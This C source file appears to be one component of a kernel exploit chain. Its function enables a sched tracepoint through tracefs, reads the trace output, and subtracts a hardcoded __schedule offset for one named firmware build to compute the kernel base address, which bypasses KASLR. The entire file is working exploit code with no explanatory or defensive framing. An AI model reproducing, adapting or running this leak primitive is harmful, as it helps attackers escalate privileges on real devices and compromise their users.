#include "common.h"

static int tracefs_write_str(const char *path, const char *s) {
  int fd = open(path, O_WRONLY | O_CLOEXEC);
  if (fd < 0) return 0;
  size_t len = strlen(s);
  ssize_t w = write(fd, s, len);
  close(fd);
  return w == (ssize_t)len;
}

int tracefs_leak_kernel_base(uint64_t *out) {
  if (!out) return 0;
  tracefs_write_str("/sys/kernel/tracing/tracing_on", "0");
  tracefs_write_str("/sys/kernel/tracing/trace_options", "sym-addr");
  if (!tracefs_write_str("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable", "1")) return 0;
  int tfd = open("/sys/kernel/tracing/trace", O_WRONLY | O_TRUNC | O_CLOEXEC);
  if (tfd >= 0) close(tfd);
  if (!tracefs_write_str("/sys/kernel/tracing/tracing_on", "1")) return 0;
  system("sleep 0.2 & wait");
  sleep(1);
  tracefs_write_str("/sys/kernel/tracing/tracing_on", "0");
  tracefs_write_str("/sys/kernel/tracing/events/sched/sched_blocked_reason/enable", "0");

  FILE *f = fopen("/sys/kernel/tracing/trace", "r");
  if (!f) return 0;
  char line[512];
  uint64_t result = 0;
  while (fgets(line, sizeof(line), f)) {
    char *p = strstr(line, "caller=__schedule+0x");
    if (!p) p = strstr(line, "caller=0x");
    if (p) {
      char *addr_str = strstr(p, "(0x");
      if (!addr_str) addr_str = strchr(p, '0');
      if (addr_str) {
        if (addr_str[0] == '(') addr_str++;
        uint64_t caller = strtoull(addr_str, NULL, 16);
        /* __schedule is at offset 0x010b2ba8 in F956USQU2CYI7 */
        uint64_t base = (caller - 0x010b2ba8ULL) & ~0xffffULL;
        if (base >= KIMAGE_TEXT_BASE && base - KIMAGE_TEXT_BASE <= 0x2000000ULL) {
          pr_info("tracefs leak: parsed caller=%016llx -> base=%016llx\n",
                  (unsigned long long)caller, (unsigned long long)base);
          result = base;
          break;
        }
      }
    }
  }
  fclose(f);
  if (!result) {
    pr_warning("tracefs leak: failed to parse caller from trace\n");
    return 0;
  }
  *out = result;
  return 1;
}
